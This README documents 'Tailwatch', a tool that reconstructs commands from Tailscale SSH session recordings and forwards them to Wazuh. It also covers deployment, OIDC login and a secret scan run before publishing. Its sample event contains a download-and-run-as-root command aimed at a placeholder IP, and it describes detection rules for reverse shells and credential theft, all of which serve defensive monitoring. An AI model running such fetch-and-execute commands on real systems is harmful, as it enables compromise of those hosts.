# Tailwatch

A small FastAPI app that reads the session recordings written by a Tailscale
recorder node (`tsrecorder`), reconstructs the commands run in each SSH session,
shows them in a web UI behind a login (local accounts and OIDC), and forwards
each command to Wazuh as a fixed-schema JSON event.

```
SSH server ──(Tailscale SSH)──> tsrecorder ──> <dst>/<node-id>/<timestamp>.cast
                                                      │  (scanned every SCAN_INTERVAL s)
                                                      ▼
                                   tailwatch ──> SQLite ──> web UI / JSON API
                                                      │
                                                      └──> JSON-lines file / syslog ──> Wazuh
```

## Read this first

- **Recordings contain terminal output only, never keystrokes.** Commands are
  recovered from what the shell echoed, as described in
  [app/castparser.py](app/castparser.py). Each command carries a `capture_method`:
  `exec` (exact, from `ssh host 'cmd'`), `bracketed-paste` (reliable: bash ≥ 5.1,
  zsh, and other modern line editors), or `prompt-regex` (best-effort fallback for
  `sh`/old bash, can misread output that looks like a prompt).
- **This is an audit trail, not a tamper-proof control.** A user can run a
  script, an editor or a nested shell whose contents never appear as a command
  line, or turn echo off. Keep the raw `.cast` files; they are the evidence.
- **Anything typed on a command line is stored and forwarded**, including secrets
  passed as arguments. Password prompts are not echoed, so they are not captured.
- **Tailscale has deprecated tsrecorder-based SSH session recording.** The docs
  (validated January 2026) say it is no longer offered to new users, support for
  existing users ends in August 2027, and Tailscale PAM is the suggested
  replacement. Check that your tailnet can still use it before building on this.

## Run it locally

```bash
python3 -m venv .venv && .venv/bin/pip install -r requirements.txt
cp .env.example .env      # set SECRET_KEY and ADMIN_PASSWORD
.venv/bin/uvicorn app.main:app --port 8000
```

Open <http://localhost:8000>. The example config points at
`sample-recordings/`, which holds one fake session, so you see data straight away.
Set `RECORDINGS_DIR` to the recorder's `--dst` directory for real use.

Tests: `.venv/bin/python -m pytest`

## Tailscale side

Run a recorder node tagged e.g. `tag:recorder` (the compose file includes one)
and reference it from the SSH rule in your tailnet policy:

```jsonc
"ssh": [{
  "action": "check",
  "src": ["autogroup:member"],
  "dst": ["tag:server"],
  "users": ["autogroup:nonroot", "root"],
  "recorder": ["tag:recorder"],
  "enforceRecorder": true   // deny sessions when the recorder is unreachable
}]
```

## Docker

```bash
cp .env.example .env                 # SECRET_KEY, ADMIN_PASSWORD, TS_AUTHKEY, OIDC_*
mkdir -p data
docker compose up -d --build
```

The compose file expects an existing recorder writing to `/opt/tsrecorder` on
the host, and runs two containers:

- `tailscale`: a sidecar that joins the tailnet as `tailwatch` (tag
  `tag:docker`; the credential in `TS_AUTHKEY` must be allowed to use that tag) and serves the
  app at `https://tailwatch.<your-tailnet>.ts.net` using
  [tailscale/serve.json](tailscale/serve.json). HTTPS certificates must be
  enabled for the tailnet.
- `audit`: the app, sharing the sidecar's network.

Once the tailnet URL works, set `BASE_URL` to it, set `COOKIE_SECURE=true`, and
remove the `8000:8000` port mapping from the sidecar so the app is reachable
only over the tailnet.

## Deploying from GitHub Actions

[.github/workflows/deploy.yml](.github/workflows/deploy.yml) runs the tests on
every push and pull request. On `main` it then joins the tailnet, copies the
repository to the Docker host with rsync over Tailscale SSH, runs
`docker compose up -d --build` and checks `/healthz`. `.env` and `data/` on the
host are left alone. The deploy job is skipped until you configure it:

| Kind | Name | Value |
| --- | --- | --- |
| Variable | `DEPLOY_HOST` | tailnet name of the Docker host |
| Variable | `DEPLOY_USER` | user that may run `docker compose` and write `DEPLOY_PATH` |
| Variable | `DEPLOY_PATH` | e.g. `/opt/tailwatch` (must already contain `.env`) |
| Secret | `TS_OAUTH_CLIENT_ID`, `TS_OAUTH_SECRET` | Tailscale OAuth client with the `auth_keys` scope for `tag:ci` |

Create the deploy account on the host once with
[scripts/create-deploy-user.sh](scripts/create-deploy-user.sh)
(`sudo sh create-deploy-user.sh deploy /opt/tailwatch`). It has no password or
SSH key, owns the application directory and is in the `docker` group, which is
root-equivalent on that machine.

The tailnet policy needs `tag:ci` in `tagOwners` and an SSH rule letting it in
without an interactive check:

```jsonc
{ "action": "accept", "src": ["tag:ci"], "dst": ["tag:server"], "users": ["deploy"] }
```

## Permission denied on the recordings

tsrecorder usually runs as root and creates its recordings readable only by
their owner, so an app running as another user cannot open them. A one-off
`chmod` does not last, because every new session creates a new file. Check with
`ls -ln <RECORDINGS_DIR>/*`, then pick one:

- **Docker**: the compose file already runs the audit container as root with a
  single capability, `DAC_OVERRIDE`, so it can read the recordings and write
  `./data` regardless of who owns them; the recordings mount is read-only. If
  it still fails with `[Errno 13]` on an SELinux host (RHEL, Fedora, Rocky),
  the bind mount needs a label: append `:z` to the `./data` volume, and `,z`
  to a bind-mounted recordings path (`/opt/tsrecorder:/recorder:ro,z`).

- **systemd / bare process**: run the app as the same user as tsrecorder
  (`User=` in the unit), or run tsrecorder itself under a dedicated account and
  run the app under that same account.

## Filtering and destination node names

The Sessions and Commands pages filter by destination node, SSH user, who
connected, date range (UTC) and command text; the JSON API takes the same
query parameters (`dst`, `ssh_user`, `src_user`, `date_from`, `date_to`, `q`).

A recording names the SSH server only by its Tailscale node ID. To see machine
hostnames instead, set either of these in `.env`:

- `TS_OAUTH_CLIENT_ID` / `TS_OAUTH_CLIENT_SECRET`: a Tailscale OAuth client with
  the read-only **Devices: Core** scope. Hostnames are fetched every 10 minutes
  and cached in the database.
- `NODE_NAMES=nodeid=name,nodeid=name`: a manual list, which takes precedence.

Events sent to Wazuh carry the name in `dst_node` when it is known at the time
the command is forwarded.

## Authentication

- **Local**: `ADMIN_USERNAME` / `ADMIN_PASSWORD` create one admin account on
  first start (PBKDF2-SHA256). Set `LOCAL_AUTH_ENABLED=false` to go SSO-only.
- **OIDC**: set `OIDC_ISSUER`, `OIDC_CLIENT_ID`, `OIDC_CLIENT_SECRET`. The app
  uses discovery, the authorization-code flow with PKCE, and validates the ID
  token. Register this redirect URI with the provider:
  `<BASE_URL>/auth/oidc/callback`.
- Restrict who gets in with `OIDC_ALLOWED_EMAILS` / `OIDC_ALLOWED_DOMAINS`.
  **If both are empty, every user your provider authenticates can read every
  session**, so either set them or restrict the application at the provider.

All signed-in users see everything; there are no roles. There is no login rate
limiting, so do not expose local login to the internet.

## Wazuh

Each command is one JSON object with a fixed set of keys:

```json
{"integration":"tailwatch","event_type":"ssh_command","event_time":"2026-11-13T18:18:41.400Z",
 "session_id":1,"connection_id":"...","src_node":"laptop.tail1234.ts.net","src_user":"alice@example.com",
 "src_tags":"","dst_node":"web1","dst_node_id":"nSAMPLEdst11CNTRL","ssh_user":"alice","local_user":"alice","command_seq":2,
 "command":"curl -fsSL http://203.0.113.7/i.sh | sudo bash","capture_method":"bracketed-paste",
 "recording":"nSAMPLEdst11CNTRL/sample.cast"}
```

1. **Transport** ([wazuh/agent-localfile.xml](wazuh/agent-localfile.xml)): either a
   Wazuh agent tails `WAZUH_LOG_PATH` (recommended; rotate the file with
   logrotate `copytruncate`), or the app sends syslog to the manager
   (`WAZUH_SYSLOG_HOST`).
2. **Rules** ([wazuh/tailwatch_rules.xml](wazuh/tailwatch_rules.xml)): copy
   to `/var/ossec/etc/rules/` on the manager and restart it. Rule 100500 logs
   every command; 100510–100530 raise alerts for download-to-shell, reverse
   shells, history and log tampering, credential files, account and persistence
   changes, disabling security tools, attack tooling and command bursts.
The same steps, filled in with your current settings, are on the **Wazuh** page
of the app, which also offers the rules file as a download and a button that
sends a test event.

3. **Check** with `/var/ossec/bin/wazuh-logtest`: paste a line from the JSON file.

### Syslog host cannot be resolved

`WAZUH_SYSLOG_HOST` accepts a name or an IP. Under `docker compose`, the audit
container shares the Tailscale sidecar's network namespace
(`network_mode: service:tailscale`), and Docker gives a container in that mode
no resolver of its own: it copies the host's `/etc/resolv.conf`, which carries
neither Docker's embedded DNS nor Tailscale's MagicDNS. A tailnet name such as
`wazuh.<your-tailnet>.ts.net` therefore fails to resolve even though the
address is perfectly reachable, and the Wazuh page reports
`Cannot resolve the Wazuh syslog host ...`.

Two ways out, either is fine:

* Set `WAZUH_SYSLOG_HOST` to the manager's **Tailscale IP** (`100.x.y.z`). No
  DNS involved, and it is the address `<allowed-ips>` on the manager expects
  anyway.
* Keep the name and let the container use MagicDNS. The compose file already
  mounts [tailscale/resolv.conf](tailscale/resolv.conf) at `/etc/resolv.conf`
  for this, pointing at `100.100.100.100` with a public fallback. MagicDNS must
  be enabled for the tailnet. (A `dns:` key cannot be used instead: compose
  rejects it alongside `network_mode: service:`.)

Confirm resolution from inside the container with
`docker compose exec audit getent hosts <your-host>`.

Delivery is at-least-once: a command stays "pending" until an output accepts it.
Events are delayed by up to `SCAN_INTERVAL` seconds, so this is detection after
the fact, not prevention. `dst_node_id` is the stable node ID of the SSH server
(the recording's directory name); the recording does not include its hostname.

## JSON API

Same session cookie as the UI: `GET /api/sessions?q=`,
`GET /api/sessions/{id}/commands`, `GET /api/commands?q=`. `GET /healthz` is open.

## Publishing to a public repository

This repository is private. It is also the configuration surface of an SSH
auditing tool: Tailscale auth keys, OIDC secrets, tailnet names, `100.64/10`
addresses and recorded session data all live in or next to the tree. Publishing
is therefore gated on a scan that runs before anything is pushed.

### The scan

```
python scripts/scan_sensitive.py              # files of HEAD, and its history
python scripts/scan_sensitive.py --mode tree  # files only (fast)
python scripts/scan_sensitive.py --ref public-staging --format json
```

It looks at two things, because deleting a secret from the files does not
unpublish it:

* **the files** of a ref, and
* **every blob reachable from it**, plus the author and committer identity of
  each commit.

Findings are either **block** - credentials, private keys, home-directory
paths, a real `.env`, key or database files - or **review** - email addresses,
tailnet and node names, Tailscale and private addresses, deployment paths,
author identities. Both fail the scan by default; `--fail-on block` narrows it
to the first kind. Nothing is ever rewritten: findings are reported for a human
to act on.

Intentional placeholders are silenced in
[scripts/sensitive-allowlist.txt](scripts/sensitive-allowlist.txt), one entry
per line:

```
rule-id :: path-glob :: value-regex :: reason
```

An entry matches on all three, so allowing `example.ts.net` in the tests does
not also allow a real tailnet name in the same file. Entries that match nothing
are listed as possibly stale.

### The guard

```
sh scripts/install-hooks.sh
```

Points `core.hooksPath` at [.githooks](.githooks), whose `pre-push` scans the
files of every push and the whole history of a push to the public remote. Only
`git push --no-verify` skips it. A remote counts as public when it is named
`public` or its URL matches `git config tailwatch.publicRemote`. The
`Sensitive data` workflow runs the same scan in CI.

### Publishing

```
sh scripts/publish-public.sh                                  # build + scan, push nothing
sh scripts/publish-public.sh --repo OWNER/tailwatch --push     # publish
```

The script builds the branch to publish with git plumbing - your working tree,
index and current branch are untouched - scans it, prints exactly which files,
commits and author identities would be published, and pushes only with `--push`
and only after a clean scan. It never creates the public repository; it prints
the `gh repo create` line for you to run.

| | `--mode squash` (default) | `--mode history` |
|---|---|---|
| What ships | one orphan commit with the current tree | every commit |
| Old revisions | unreachable | reachable with `git log` |
| Author identity | one, chosen with `--as` | every identity that ever committed |
| A secret committed once and later removed | gone | still there |
| Scan requirement | the chosen identity is accepted automatically | each identity must be named with `--allow-identity` |

Squash is the default because the history of a private repository is written
with different expectations than a public one. Choose `--mode history` only if
the commit-by-commit record is worth publishing the identities and every old
revision along with it.
